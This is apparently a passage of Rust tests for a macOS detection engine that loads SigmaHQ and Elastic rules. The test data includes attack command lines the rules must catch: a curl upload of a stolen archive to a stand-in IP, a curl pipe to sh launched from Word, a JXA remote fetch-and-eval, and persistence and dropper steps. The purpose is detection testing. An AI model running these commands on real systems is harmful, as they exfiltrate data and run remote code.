                "process.args".into(),
                "process.name".into()
            ]))
        );
    }

    /// SigmaHQ's rules match what they matched before another set was shipped beside them:
    /// over every event the fast path's test makes, the rules of SigmaHQ's set alone and the
    /// same rules among all the sets match the same, and are placed the same.
    #[test]
    fn sigmahq_s_rules_match_as_they_did_alone() {
        let alone = Rules::of(&[&SIGMAHQ]);
        let all = Rules::shipped();
        let sigma = |rules: &Rules, s: Subject| -> Vec<&'static str> {
            rules
                .evaluate(s)
                .iter()
                .filter(|m| std::ptr::eq(m.meta.source, &SIGMAHQ))
                .map(|m| m.file)
                .collect()
        };
        let (starts, files) = starts_from_rules();
        let mut matched = 0;
        for s in starts.iter().flat_map(variants) {
            let before = sigma(&alone, Subject::Start(&s));
            matched += before.len();
            assert_eq!(before, sigma(all, Subject::Start(&s)), "{s:?}");
        }
        for f in files.iter().flat_map(file_variants) {
            assert_eq!(
                sigma(&alone, Subject::File(&f)),
                sigma(all, Subject::File(&f)),
                "{f:?}"
            );
        }
        assert!(matched > 100, "{matched}");
        for (a, b) in alone.rules.iter().zip(&all.rules) {
            assert_eq!((a.file, &a.placement), (b.file, &b.placement));
        }
    }

    /// How a set's schema decides what is done to an event: SigmaHQ's rules see a path in
    /// `/private` under its short name too, since their authors write `/tmp/...`; Elastic's
    /// translated rules see the path only as Endpoint Security gives it, as their translation
    /// was checked.
    #[test]
    fn only_sigmahq_s_rules_see_a_path_through_macos_links_into_private() {
        assert!(SIGMA_TAXONOMY.links);
        assert!(!ECS.links);
        let elastic = Rules::load_as(
            &ELASTIC,
            &[(
                "tmp.yml",
                translated(
                    "  s1: {\"file.path|cased\": [\"/tmp/x/*\"]}\n  condition: s1\n",
                    FILE_CATEGORY,
                    "",
                ),
            )],
        );
        let sigma = Rules::load(&[(
            "tmp.yml",
            "title: Invented\nid: 00000000-0000-4000-8000-000000000008\nstatus: test\n\
             level: high\nlogsource:\n    category: file_event\n    product: macos\n\
             detection:\n    selection:\n        TargetFilename|startswith: '/tmp/x/'\n    condition: selection\n",
        )]);
        let resolved = file("/bin/cp", "/private/tmp/x/a", None);
        let short = file("/bin/cp", "/tmp/x/a", None);
        assert!(elastic.evaluate(&resolved).is_empty());
        assert_eq!(elastic.evaluate(&short).len(), 1);
        assert_eq!(elastic.evaluate_each(&resolved).len(), 0);
        assert_eq!(sigma.evaluate(&resolved).len(), 1);
    }

    /// An argument with no characters adds no space to the command line a rule reads, under
    /// Sigma's name and Elastic's: SigmaHQ's "Space After Filename - macOS" stays silent on a
    /// program run with an empty argument, last or in the middle, and fires on one whose last
    /// argument ends in a space or is a space; a rule on `process.command_line` does the same.
    #[test]
    fn an_empty_argument_adds_no_space_a_rule_matches() {
        const SPACE_AFTER_FILENAME: &str = "b6e2a2e3-2d30-43b1-a4ea-071e36595690";
        let image = "/Users/example/bin/example-tool";
        let empty = start(image, &["example-tool", "", "--name", ""], "/bin/zsh");
        let spaced = start(
            image,
            &["example-tool", "--name", "report.txt "],
            "/bin/zsh",
        );
        let only_spaces = start(image, &["example-tool", "--name", " "], "/bin/zsh");
        let sigma = Rules::shipped();
        assert!(!fires(sigma, SPACE_AFTER_FILENAME, &empty));
        assert!(fires(sigma, SPACE_AFTER_FILENAME, &spaced));
        assert!(fires(sigma, SPACE_AFTER_FILENAME, &only_spaces));
        let elastic = Rules::load_as(
            &ELASTIC,
            &[(
                "space.yml",
                translated(
                    "  s1: {\"process.command_line|endswith\": [\" \"]}\n  \
                     s2: {\"process.command_line|contains\": [\"  \"]}\n  condition: s1 or s2\n",
                    CATEGORY,
                    "",
                ),
            )],
        );
        assert!(elastic.evaluate(&empty).is_empty());
        assert_eq!(elastic.evaluate(&spaced).len(), 1);
    }

    /// Every part of an event a translated rule reads, under Elastic's name, as the translation
    /// was checked on: the program's name is the last part of its path, the arguments one text
    /// with each between NULs and absent when there are none, their count a number, a file's
    /// name and extension from its path, the kind of event and its action Elastic Defend's
    /// words, the user's name from the user database, a file event's outcome a success, and
    /// every text folded too.
    #[test]
    fn an_event_is_given_to_elastic_s_rules_under_elastic_s_names() {
        let layout = Layout::new(&ECS);
        let given = |subject: Subject, kind: Kind| -> BTreeMap<String, Option<String>> {
            let values = layout.forms(subject).remove(0);
            layout
                .names(kind)
                .iter()
                .cloned()
                .zip(values[layout.range(kind)].iter().cloned())
                .collect()
        };
        // The parent's arguments as the start's own are given, from its own start line.
        let s = start("/usr/bin/Curl", &["curl", "-K", "a b"], "/bin/zsh");
        let mut s = own_start(&s, &["zsh", "-l", ""]);
        s.working_directory = Some("/Users/example".into());
        s.user_id = Some(0);
        s.responsible_program =
            Some("/Applications/ExampleTerm.app/Contents/MacOS/ExampleTerm".into());
        // The signer of the process before the `exec` is handed to the responder, never to
        // a rule.
        s.who.instigator_signing_id = Some("com.example.zsh".into());
        s.who.instigator_team_id = Some("EXAMPLE123".into());
        s.who.instigator_platform_binary = Some(true);
        s.who.instigator_codesigning_flags = Some(570522385);
        // The program started is Apple's, as `eslogger` gives a program of macOS: signed, and
        // trusted, as two booleans with no folded copy.
        s.platform_binary = Some(true);
        s.who.codesigning_flags = Some(637606673);
        let mut want: BTreeMap<String, Option<String>> = [
            ("event.type", "start"),
            ("event.action", "exec"),
            ("process.executable", "/usr/bin/Curl"),
            ("process.name", "Curl"),
            ("process.args", "\0curl\0-K\0a b\0"),
            ("process.args_count", "3"),
            ("process.command_line", "curl -K a b"),
            ("process.parent.executable", "/bin/zsh"),
            ("process.parent.name", "zsh"),
            ("process.parent.args", "\0zsh\0-l\0\0"),
            ("process.parent.args_count", "3"),
            ("process.parent.command_line", "zsh -l"),
            (
                "process.Ext.effective_parent.executable",
                "/Applications/ExampleTerm.app/Contents/MacOS/ExampleTerm",
            ),
            ("process.Ext.effective_parent.name", "ExampleTerm"),
            ("process.working_directory", "/Users/example"),
            ("user.id", "0"),
            ("user.name", "root"),
            ("process.code_signature.exists", "true"),
            ("process.code_signature.trusted", "true"),
        ]
        .into_iter()
        .flat_map(|(n, v)| {
            let folded = (!n.ends_with("args_count") && !n.starts_with("process.code_signature"))
                .then(|| (format!("immunity.folded.{n}"), Some(fold(v))));
            [(n.to_string(), Some(v.to_string()))]
                .into_iter()
                .chain(folded)
        })
        .collect();
        for prefix in ["process", "process.parent"] {
            for id in ["team_id", "signing_id"] {
                let field = format!("{prefix}.code_signature.{id}");
                want.insert(format!("immunity.folded.{field}"), None);
                want.insert(field, None);
            }
        }
        for field in ["exists", "trusted"] {
            want.insert(format!("process.parent.code_signature.{field}"), None);
        }
        assert_eq!(given(Subject::Start(&s), Kind::Process), want);
        let bare = ProcessStart {
            executable: "/bin/x".into(),
            ..ProcessStart::default()
        };
        let none = given(Subject::Start(&bare), Kind::Process);
        for absent in [
            "process.args",
            "process.parent.executable",
            "process.parent.name",
            "process.parent.args",
            "process.parent.args_count",
            "process.parent.command_line",
            "process.Ext.effective_parent.executable",
            "process.Ext.effective_parent.name",
            "process.working_directory",
            "user.id",
            "user.name",
        ] {
            assert_eq!(none[absent], None, "{absent}");
        }
        assert_eq!(none["process.args_count"].as_deref(), Some("0"));
        // The count is given as a number, so a rule can compare it.
        let count = |rule: &str| {
            let rules = Rules::load_as(
                &ELASTIC,
                &[(
                    "count.yml",
                    translated(
                        &format!("  s1: {{{rule}}}\n  condition: s1\n"),
                        CATEGORY,
                        "",
                    ),
                )],
            );
            rules.evaluate(&s).len()
        };
        assert_eq!(count("\"process.args_count|lte\": 3"), 1);
        assert_eq!(count("\"process.args_count|lt\": 3"), 0);
        assert_eq!(count("\"process.args_count\": 3"), 1);
        // A file created, and one renamed; the signing id of the program that did it only
        // where the line gives it, and whether it is signed and trusted only where its flags
        // say: a team's signature is signed, and its trust not known.
        let created = given(
            Subject::File(&FileEvent {
                signing_id: Some("com.example.Java".into()),
                team_id: Some("EXAMPLE123".into()),
                platform_binary: Some(false),
                codesigning_flags: Some(570522385),
                ..file("/usr/bin/Java", "/opt/a/B.Class", None)
            }),
            Kind::File,
        );
        let renamed = given(
            Subject::File(&file("/bin/mv", "/Users/example/.bashrc", Some("/tmp/a"))),
            Kind::File,
        );
        let pick = |m: &BTreeMap<String, Option<String>>, names: &[&str]| -> Vec<Option<String>> {
            names.iter().map(|n| m[*n].clone()).collect()
        };
        let names = [
            "event.type",
            "event.action",
            "event.outcome",
            "file.path",
            "file.name",
            "file.extension",
            "process.executable",
            "process.name",
            "immunity.folded.file.name",
            "process.code_signature.signing_id",
            "process.code_signature.exists",
            "process.code_signature.trusted",
        ];
        let some =
            |v: &[&str]| -> Vec<Option<String>> { v.iter().map(|s| Some(s.to_string())).collect() };
        let mut want = some(&[
            "creation",
            "creation",
            "success",
            "/opt/a/B.Class",
            "B.Class",
            "Class",
            "/usr/bin/Java",
            "Java",
            "b.class",
            "com.example.Java",
            "true",
            "",
        ]);
        want[11] = None;
        assert_eq!(pick(&created, &names), want);
        let mut want = some(&[
            "change",
            "rename",
            "success",
            "/Users/example/.bashrc",
            ".bashrc",
            "",
            "/bin/mv",
            "mv",
            ".bashrc",
            "",
            "",
            "",
        ]);
        want[5] = None;
        want[9] = None;
        want[10] = None;
        want[11] = None;
        assert_eq!(pick(&renamed, &names), want);
        assert_eq!(created.len(), 12 + 10);
        for (path, extension) in [
            ("/tmp/notes.", None),
            ("/tmp/a.tar.gz", Some("gz")),
            ("/tmp/.d/x", None),
        ] {
            let f = given(Subject::File(&file("/bin/cp", path, None)), Kind::File);
            assert_eq!(f["file.extension"].as_deref(), extension, "{path}");
        }
    }

    /// Two fields Elastic's rules read that need nothing more collected, judged on lines as the
    /// collector writes them. A file created or renamed is reported after it happened, so its
    /// `event.outcome` is `success`. `user.name` is the name of the effective user, `user.id`'s,
    /// from the user database: user id 0 is `root`. A user id with no account gives no name, so
    /// a rule that asks for one does not match, and an id past what a user id holds is never
    /// taken for another by wrapping round to 0.
    #[test]
    fn a_file_event_succeeded_and_a_program_start_names_its_user() {
        let rule = |detection: &str, category: &str| {
            let rules = Rules::load_as(
                &ELASTIC,
                &[(
                    "invented.yml",
                    translated(
                        &format!("  s1: {{{detection}}}\n  condition: s1\n"),
                        category,
                        "",
                    ),
                )],
            );
            assert_eq!(
                rules.rules[0].placement,
                Placement::Evaluated,
                "{detection}"
            );
            rules
        };
        let read = |line: &str| crate::events::line(line.as_bytes()).unwrap();
        for kind in [
            r#""create":{"destination":"/Users/example/a""#,
            r#""rename":{"source":"/Users/example/b","destination":"/Users/example/a""#,
        ] {
            let crate::events::Line::File {
                event: Some(event), ..
            } = read(&format!(
                r#"{{"schema_version":1,"seq_num":1,"time":"2026-10-04T00:00:03Z","process":{{"executable":{{"path":"/usr/bin/touch"}}}},"event":{{{kind}}}}}}}"#
            ))
            else {
                panic!("{kind}")
            };
            for (outcome, fired) in [("success", 1), ("failure", 0)] {
                let rules = rule(
                    &format!("\"event.outcome|cased\": [\"{outcome}\"]"),
                    FILE_CATEGORY,
                );
                assert_eq!(rules.evaluate(&*event).len(), fired, "{kind} {outcome}");
            }
        }
        let root = rule("\"user.name|cased\": [\"root\"]", CATEGORY);
        let start = |euid: u64| {
            let crate::events::Line::Exec { start, .. } = read(&format!(
                r#"{{"schema_version":1,"version":10,"seq_num":1,"global_seq_num":1,"time":"2026-10-04T00:00:02Z","process":{{"executable":{{"path":"/bin/zsh"}}}},"event":{{"exec":{{"args":["tool-x"],"target":{{"executable":{{"path":"/Users/example/bin/tool-x"}},"audit_token":{{"pid":501,"euid":{euid},"pidversion":7}},"ppid":401}}}}}}}}"#
            )) else {
                panic!("{euid}")
            };
            start
        };
        assert_eq!(root.evaluate(&*start(0)).len(), 1);
        // User id 1 is `daemon` on every Mac: the name is looked up, never assumed.
        let daemon = rule("\"user.name|cased\": [\"daemon\"]", CATEGORY);
        assert_eq!(daemon.evaluate(&*start(1)).len(), 1);
        assert_eq!(daemon.evaluate(&*start(0)).len(), 0);
        // No account has user id 4,000,000,000, and 2^32 wraps round to 0 as a `uid_t`.
        for other in [501, 4_000_000_000, 1 << 32] {
            assert_eq!(root.evaluate(&*start(other)).len(), 0, "{other}");
        }
        let layout = Layout::new(&ECS);
        let at = layout.field(Kind::Process, "user.name").unwrap();
        for nobody in [4_000_000_000, 1 << 32] {
            let s = start(nobody);
            assert_eq!(s.user_id, Some(nobody as i64));
            assert_eq!(layout.forms(Subject::Start(&s))[0][at], None, "{nobody}");
        }
    }

    /// No false calm over an older log. A rule that reads a field only a collector that keeps
    /// one of `KEEPS` fills is not asked about a line whose collector did not keep it: such a
    /// line lacks the field, and a rule that negates it would match, one that asks for it would
    /// miss, either way judging what the line cannot say. What it needs is known from every
    /// field it names, a folded copy included; a rule that names none is asked as before.
    #[test]
    fn a_rule_that_reads_what_an_earlier_collector_did_not_keep_is_not_asked_about_its_lines() {
        use crate::events::{IDENTITY, SCRIPT, SIGNATURE};
        let load = |s2: &str| {
            Rules::load_as(
                &ELASTIC,
                &[(
                    "signer.yml",
                    translated(
                        &format!(
                            "  s1: {{\"file.name|cased\": [\"StartupParameters.plist\"]}}\n  s2: {{{s2}}}\n  condition: \"s1 and not s2\"\n"
                        ),
                        FILE_CATEGORY,
                        "",
                    ),
                )],
            )
        };
        let plist = "/Library/StartupItems/x/StartupParameters.plist";
        let signed = |id: Option<&str>, kept| FileEvent {
            signing_id: id.map(str::to_string),
            kept,
            ..file("/bin/cp", plist, None)
        };
        let both = |rules: &Rules, f: &FileEvent| {
            let fired = rules.evaluate(f).len();
            assert_eq!(fired, rules.evaluate_each(f).len());
            fired
        };
        for s2 in [
            "\"process.code_signature.signing_id|cased\": [\"com.apple.shove\"]",
            "\"immunity.folded.process.code_signature.signing_id|re\": \"^com\\\\.apple\\\\.shove$\"",
        ] {
            let rules = load(s2);
            let l = &rules.rules[0];
            assert_eq!(l.placement, Placement::Evaluated, "{s2}");
            assert_eq!(
                (l.needs, l.needs_fields.as_slice()),
                (
                    SIGNATURE,
                    ["process.code_signature.signing_id".to_string()].as_slice()
                ),
                "{s2}"
            );
            assert!(l.silenced_by(SIGNATURE) && !l.silenced_by(IDENTITY | SCRIPT));
            let now = IDENTITY | SIGNATURE;
            assert_eq!(
                both(&rules, &signed(Some("com.example.cp"), now)),
                1,
                "{s2}"
            );
            assert_eq!(
                both(&rules, &signed(Some("com.apple.shove"), now)),
                0,
                "{s2}"
            );
            // Kept, and eslogger gave none: the rule judges the line.
            assert_eq!(both(&rules, &signed(None, now)), 1, "{s2}");
            // A line of a collector that did not keep it: never asked.
            assert_eq!(both(&rules, &signed(None, IDENTITY)), 0, "{s2}");
            assert!(rules.judge(&signed(None, IDENTITY)).not_judged.is_empty());
        }
        // A selection that is a list of maps names its fields as much as one map does.
        let listed = Rules::load_as(
            &ELASTIC,
            &[(
                "listed.yml",
                translated(
                    "  s1: [{\"process.name|cased\": [\"cp\"]}, {\"process.code_signature.signing_id|cased\": [\"x\"]}]\n  condition: s1\n",
                    FILE_CATEGORY,
                    "",
                ),
            )],
        );
        assert_eq!(listed.rules[0].needs, SIGNATURE);
        // A rule that judges nothing here anyway is not said to be silenced by the collector.
        let never = load(
            "\"process.code_signature.signing_id|cased\": [\"com.apple.shove\"], \"process.code_signature.subject_name\": [\"Example\"]",
        );
        assert!(matches!(
            never.rules[0].placement,
            Placement::NotEvaluated(Reason::NeedsFields(_))
        ));
        assert_eq!(never.rules[0].needs, SIGNATURE);
        assert!(!never.rules[0].silenced_by(SIGNATURE));
        let plain = load("\"process.name|cased\": [\"cp\"]");
        assert_eq!(plain.rules[0].needs, 0);
        assert!(!plain.rules[0].silenced_by(crate::events::ALL_KEPT));
        assert_eq!(both(&plain, &signed(None, 0)), 0);
        assert_eq!(
            both(
                &plain,
                &FileEvent {
                    executable: "/bin/mv".into(),
                    ..signed(None, 0)
                }
            ),
            1
        );
        // A program start is judged by what its own line carries the same way.
        let cwd = testing::process_kept();
        assert_eq!(cwd.rules[0].needs, SCRIPT);
        let at = |kept| ProcessStart {
            working_directory: Some("/Users/x".into()),
            kept,
            ..start("/bin/cp", &[], "/bin/zsh")
        };
        assert_eq!(cwd.evaluate(&at(SCRIPT)).len(), 1);
        assert_eq!(cwd.evaluate_each(&at(SCRIPT)).len(), 1);
        assert_eq!(cwd.evaluate(&at(IDENTITY | SIGNATURE)).len(), 0);
        assert_eq!(cwd.evaluate_each(&at(IDENTITY | SIGNATURE)).len(), 0);
    }

    /// Elastic's severity is the level of the same name, and the rule's id and name are
    /// Elastic's own, so a finding and a listing name the rule as Elastic does.
    #[test]
    fn an_elastic_rule_keeps_its_severity_id_and_name() {
        let rules = Rules::shipped();
        for (path, text) in ELASTIC_SHIPPED {
            // A sequence's own fields are in its correlation, its last document.
            let yaml = documents(text).pop().unwrap();
            let l = rules
                .rules
                .iter()
                .find(|l| std::ptr::eq(l.source, &ELASTIC) && l.file == *path)
                .unwrap();
            let m = l.meta.as_ref().unwrap();
            assert_eq!(m.level_name(), yaml["elastic"]["severity"].as_str());
            assert_eq!(Some(m.id.as_str()), yaml["elastic"]["rule_id"].as_str());
            assert_eq!(m.name, format!("elastic:{}", m.id));
            assert_eq!(Some(m.title.as_str()), yaml["title"].as_str());
            assert_eq!(m.author.as_deref(), yaml["author"].as_str(), "{path}");
            assert!(m.author.is_some(), "{path}");
        }
    }

    /// Every behaviour rule is loaded as its own file says: no level, since its record states no
    /// severity and no risk score, and Elastic's id and name, so a listing names it as Elastic
    /// does. A file whose record states a severity would not load (see
    /// `a_rule_of_a_set_that_states_no_level_is_evaluated_and_raises_nothing_by_itself`).
    #[test]
    fn an_elastic_behaviour_rule_keeps_its_id_and_name_and_states_no_level() {
        let rules = Rules::shipped();
        for (path, text) in ELASTIC_BEHAVIOUR_SHIPPED {
            let yaml = documents(text).pop().unwrap();
            let l = rules
                .rules
                .iter()
                .find(|l| std::ptr::eq(l.source, &ELASTIC_BEHAVIOUR) && l.file == *path)
                .unwrap();
            let m = l.meta.as_ref().unwrap();
            assert!(yaml["elastic"]["severity"].is_null(), "{path}");
            assert!(yaml["elastic"]["risk_score"].is_null(), "{path}");
            assert!(
                yaml.as_mapping()
                    .unwrap()
                    .keys()
                    .filter_map(Value::as_str)
                    .all(|k| !k.eq_ignore_ascii_case("level")),
                "{path}"
            );
            assert_eq!(m.level, None, "{path}");
            assert_eq!(Some(m.id.as_str()), yaml["elastic"]["rule_id"].as_str());
            assert_eq!(m.name, format!("elastic-behaviour:{}", m.id));
            assert_eq!(Some(m.title.as_str()), yaml["title"].as_str());
        }
    }

    /// The shipped rules for file events, by id.
    const FILE_RULES: [&str; 5] = [
        "23c43900-e732-45a4-8354-63e4a6c187ce",
        "2db0458c-05c9-4069-a26f-77becd9c8c13",
        "4f394635-13ef-4599-b677-3353e0f84f55",
        "dfe8b941-4e54-4242-b674-6b613d521962",
        "e710a880-1f18-4417-b6a0-b5afdf7e3023",
    ];

    /// The Detection Rule License: the shipped rules carry the URI of the rule set and of the
    /// licence, and the commit they were copied at is the one the program reports.
    #[test]
    fn the_notice_names_the_source_the_commit_and_the_licence() {
        let notice = include_str!("../rules/sigma/NOTICE");
        assert!(notice.contains(SOURCE));
        assert!(notice.contains(COMMIT));
        assert!(notice.contains("https://github.com/SigmaHQ/Detection-Rule-License"));
        assert!(notice.contains("Detection Rule License (DRL) 1.1"));
    }

    /// A rule's description is given as its words, its white space one space: the line breaks
    /// of a YAML block are not part of what it says, and the rules page draws it as one line.
    #[test]
    fn a_rule_s_description_is_given_as_its_words_on_one_line() {
        let yaml = format!(
            "{HEAD}status: test\nlevel: medium\ndescription: |\n  An invented helper\n  writes its report.\n{TAIL}{PLAIN}"
        );
        let rules = Rules::load(&[("description.yml", Box::leak(yaml.into_boxed_str()))]);
        let m = rules.message(None);
        let [rule] = m.evaluated.as_slice() else {
            panic!("expected the invented rule to be evaluated");
        };
        assert_eq!(
            rule.description_text.as_deref(),
            Some("An invented helper writes its report.")
        );
    }

    /// Invented rule YAML with `falsepositives` written as `notes`, read as a SigmaHQ rule.
    fn notes_of(notes: &str) -> Vec<String> {
        let yaml: Value = serde_norway::from_str(&format!(
            "title: An invented rule\nid: 0b9e4c1a-invented\nstatus: test\nlevel: high\n{notes}"
        ))
        .unwrap();
        meta(&yaml, &SIGMAHQ, 0).unwrap().false_positives
    }

    /// The notes of a rule's authors on what can match without harm are given as their words,
    /// each item whole on one line: the line breaks and indentation a translation writes are not
    /// part of what they say, and an item with no words is no note.
    #[test]
    fn a_rule_s_false_positive_notes_are_given_as_its_authors_words_each_on_one_line() {
        assert_eq!(
            notes_of(
                "falsepositives:\n  - Unknown\n  - \"  A backup tool of the invented\\n    kind,\\n    run nightly.\\n  \"\n  - \"   \"\n"
            ),
            [
                "Unknown",
                "A backup tool of the invented kind, run nightly."
            ]
        );
    }

    /// A rule that names no such notes gives none, and so does one whose `falsepositives` is not
    /// a list of strings: nothing else is taken as its authors' notes.
    #[test]
    fn a_rule_that_names_no_false_positives_gives_none() {
        assert!(notes_of("").is_empty());
        assert!(notes_of("falsepositives: An invented tool\n").is_empty());
        assert!(notes_of("falsepositives:\n  - An invented tool\n  - 7\n").is_empty());
        assert!(notes_of("falsepositives:\n  - {tool: invented}\n").is_empty());
    }

    /// A shipped rule that names notes gives them in `immunity rules`: Elastic's "Potential
    /// Prompt Injection Coercing Shell Execution", whose two items the translation writes over
    /// several indented lines, and SigmaHQ's "MacOS Scripting Interpreter AppleScript", which
    /// writes its one item plain.
    #[test]
    fn a_shipped_rule_gives_its_false_positive_notes() {
        let m = Rules::shipped().message(None);
        let notes = |id: &str| {
            (m.evaluated.iter().chain(&m.in_part).chain(&m.not_evaluated))
                .find(|s| (s.rule.as_ref()).is_some_and(|r| r.id_text == id))
                .map(|s| s.false_positives_text.clone())
                .unwrap()
        };
        let prompt = notes("30cb6dea-ce4d-4685-bd6c-9ff5b1904781");
        assert_eq!(prompt.len(), 2, "{prompt:?}");
        assert!(
            prompt[0].starts_with(
                "Approved red-team, evaluation, or detection-engineering tests that deliberately include jailbreak strings (such as DAN"
            ),
            "{prompt:?}"
        );
        assert!(
            prompt[0].ends_with("lower severity after validation."),
            "{prompt:?}"
        );
        assert_eq!(
            notes("1bc2e6c5-0885-472b-bed6-be5ea8eace55"),
            ["Application installers might contain scripts as part of the installation process."]
        );
    }

    /// The drill. Atomic Red Team's tests ffe2346c-abd5-4b45-a713-bf5f1ebd573a and
    /// e22a9e89-69c7-410f-a473-e6c212cd2292 (T1027.001), as `DRILL` writes their commands,
    /// each raise "Binary Padding - MacOS", and the summary says so; copying a file with `dd`
    /// and an ordinary `truncate` do not. A match carries what a finding will need, the rule's
    /// authors included.
    #[test]
    fn the_binary_padding_drill_fires_and_its_near_misses_do_not() {
        let rules = Rules::shipped();
        assert_eq!(DRILL_RULE, BINARY_PADDING);
        let tests: BTreeSet<&str> = DRILL.iter().map(|(t, _, _)| *t).collect();
        assert_eq!(
            tests,
            BTreeSet::from([
                "ffe2346c-abd5-4b45-a713-bf5f1ebd573a",
                "e22a9e89-69c7-410f-a473-e6c212cd2292"
            ])
        );
        for (_, image, args) in DRILL {
            assert!(
                fires(rules, BINARY_PADDING, &drill_start(image, args)),
                "{args:?}"
            );
        }
        let mut s = rules.message(None);
        for d in &s.drill {
            assert!(d.raised, "{d:?}");
        }
        s.now = Some(crate::status::rules_now(None, true));
        assert!(
            crate::lists::rules(&s, false, &crate::screen::Screen::pipe())
                .lines()
                .any(|l| {
                    l
                .starts_with("  Drill ")
                && l.ends_with(
                    " Atomic Red Team T1027.001: 4 of 4 program starts raise \"Binary Padding - MacOS\""
                )
                })
        );
        let truncate = drill_start("/usr/bin/truncate", DRILL[3].2);
        assert_eq!(
            serde_json::to_value(&s.drill[3].matches).unwrap(),
            json!([{
                "name": format!("sigma:{BINARY_PADDING}"),
                "source": "sigma",
                "set": "SigmaHQ's rule set",
                "file": "rules/macos/process_creation/proc_creation_macos_binary_padding.yml",
                "id_text": BINARY_PADDING,
                "title_text": "Binary Padding - MacOS",
                "level": "high",
                "techniques_text": ["T1027.001"],
                "author_text": "Igor Fits, Mikhail Larin, oscd.community",
                "steps": 0,
            }])
        );

        let copy = start("/bin/dd", &["dd", "if=a", "of=b"], "/bin/zsh");
        assert!(!fires(rules, BINARY_PADDING, &copy));
        let cut = start(
            "/usr/bin/truncate",
            &["truncate", "-s", "0", "f"],
            "/bin/zsh",
        );
        assert!(!fires(rules, BINARY_PADDING, &cut));

        let m = rules.evaluate(&truncate);
        let m = m.iter().find(|m| m.meta.id == BINARY_PADDING).unwrap();
        assert_eq!(m.meta.title, "Binary Padding - MacOS");
        assert_eq!(m.meta.level, Some(Level::High));
        assert_eq!(m.meta.status, Status::Test);
        assert_eq!(m.meta.techniques, ["T1027.001"]);
        assert_eq!(
            m.meta.author.as_deref(),
            Some("Igor Fits, Mikhail Larin, oscd.community")
        );
        assert_eq!(
            m.file,
            "rules/macos/process_creation/proc_creation_macos_binary_padding.yml"
        );
    }

    /// For each rule that can raise a finding, by its id, a start it must fire on and a near
    /// miss it must stay silent on, written from what the rule describes.
    pub(super) fn high_samples() -> Vec<(&'static str, ProcessStart, ProcessStart)> {
        vec![
            (
                // Amos: curl posting the archive it collected, with its build headers.
                "e710a880-1f18-4417-b6a0-b5afdf7e33da",
                start(
                    "/usr/bin/curl",
                    &[
                        "curl",
                        "-X",
                        "POST",
                        "-H",
                        "user: 7f3a",
                        "-H",
                        "BuildID: c0ffee",
                        "-H",
                        "cl: 0",
                        "--max-time",
                        "300",
                        "-F",
                        "file=@/tmp/out.zip",
                        "http://192.0.2.10/contact",
                    ],
                    "/bin/sh",
                ),
                // An ordinary upload of a zip with curl.
                start(
                    "/usr/bin/curl",
                    &[
                        "curl",
                        "-X",
                        "POST",
                        "-F",
                        "file=@/tmp/report.zip",
                        "https://example.invalid/upload",
                    ],
                    "/bin/zsh",
                ),
            ),
            (
                // Axios npm compromise: the dropper starts its AppleScript in the background.
                "a09ee860-31b3-4586-8a68-0ebd74ce0e5f",
                start(
                    "/bin/sh",
                    &[
                        "sh",
                        "-c",
                        "nohup osascript /tmp/6202033 > /dev/null 2>&1 &",
                    ],
                    "/usr/local/bin/node",
                ),
                // Cleaning a build folder.
                start("/bin/rm", &["rm", "-rf", "/tmp/build-cache"], "/bin/zsh"),
            ),
            (
                BINARY_PADDING,
                start(
                    "/bin/dd",
                    &["dd", "if=/dev/urandom", "bs=1", "count=1"],
                    "/bin/sh",
                ),
                start(
                    "/bin/dd",
                    &["dd", "if=disk.img", "of=/dev/rdisk9", "bs=1m"],
                    "/bin/zsh",
                ),
            ),
            (
                // Searching files for passwords with grep.
                "53b1b378-9b06-4992-b972-dde6e423d2b4",
                start(
                    "/usr/bin/grep",
                    &["grep", "-ri", "password", "/tmp/notes"],
                    "/bin/zsh",
                ),
                start("/usr/bin/grep", &["grep", "-r", "TODO", "src"], "/bin/zsh"),
            ),
            (
                // A Word macro starting a shell.
                "69483748-1525-4a6c-95ca-90dc8d431b68",
                start(
                    "/bin/sh",
                    &["sh", "-c", "curl -s http://192.0.2.10/a | sh"],
                    "/Applications/Microsoft Word.app/Contents/MacOS/Microsoft Word",
                ),
                // A shell starting a shell in a terminal.
                start("/bin/sh", &["sh", "-c", "ls"], "/bin/zsh"),
            ),
            (
                // JXA fetching and evaluating a script in memory.
                "f1408a58-0e94-4165-b80a-da9f96cf6fc3",
                start(
                    "/usr/bin/osascript",
                    &[
                        "osascript",
                        "-l",
                        "JavaScript",
                        "-e",
                        "eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding($.NSData.dataWithContentsOfURL($.NSURL.URLWithString('http://192.0.2.10/p')),$.NSUTF8StringEncoding)))",
                    ],
                    "/bin/zsh",
                ),
                // JXA asking Finder for its name.
                start(
                    "/usr/bin/osascript",
                    &[
                        "osascript",
                        "-l",
                        "JavaScript",
                        "-e",
                        "Application('Finder').name()",
                    ],
                    "/bin/zsh",
                ),
            ),
            (
                // PlistBuddy making a launch agent run at load.
                "65d506d3-fcfe-4071-b4b2-bcefe721bbbb",
                start(
                    "/usr/libexec/PlistBuddy",
                    &[
                        "PlistBuddy",
                        "-c",
                        "Add :RunAtLoad bool true",
                        "/tmp/home/Library/LaunchAgents/com.example.agent.plist",
                    ],
                    "/bin/sh",
                ),
                // Turning it off again.
                start(
                    "/usr/libexec/PlistBuddy",
                    &[
                        "PlistBuddy",
                        "-c",
                        "Set :RunAtLoad false",
                        "/tmp/home/Library/LaunchAgents/com.example.agent.plist",
                    ],
                    "/bin/sh",
                ),
            ),
            (
                // A run-only script compiled from a one-liner.
                "b9d9b652-d8ed-4697-89a2-a1186ee680ac",
                start(
                    "/usr/bin/osacompile",
                    &[
                        "osacompile",
                        "-x",
                        "-e",
                        "do shell script \"id\"",
                        "-o",
                        "/tmp/a.scpt",
                    ],
                    "/bin/sh",
                ),
                // An ordinary compile that keeps the source.
                start(
                    "/usr/bin/osacompile",
                    &["osacompile", "-o", "/tmp/a.scpt", "/tmp/a.applescript"],
                    "/bin/zsh",
                ),
            ),
            (
                // MeshAgent renamed, still given its service name.
                RENAMED_MESHAGENT,
                start(
                    "/tmp/.helper",
                    &["/tmp/.helper", "--meshServiceName", "Support"],
                    "/bin/sh",
                ),
                // MeshAgent under its own name.
                start(
                    "/opt/mesh/meshagent",
                    &["/opt/mesh/meshagent", "--meshServiceName", "Support"],
                    "/sbin/launchd",
                ),
            ),
            (
                // A bash one-liner cutting base64 out of an image and decoding it.
                "09a910bf-f71f-4737-9c40-88880ba5913d",
                start(
                    "/bin/bash",
                    &[
                        "/bin/bash",
                        "-c",
                        "tail -c +21453 '/Volumes/Installer/logo.jpeg' | base64 --decode > /tmp/x.zip",
                    ],
                    "/bin/sh",
                ),
                // The same from a text file.
                start(
                    "/bin/bash",
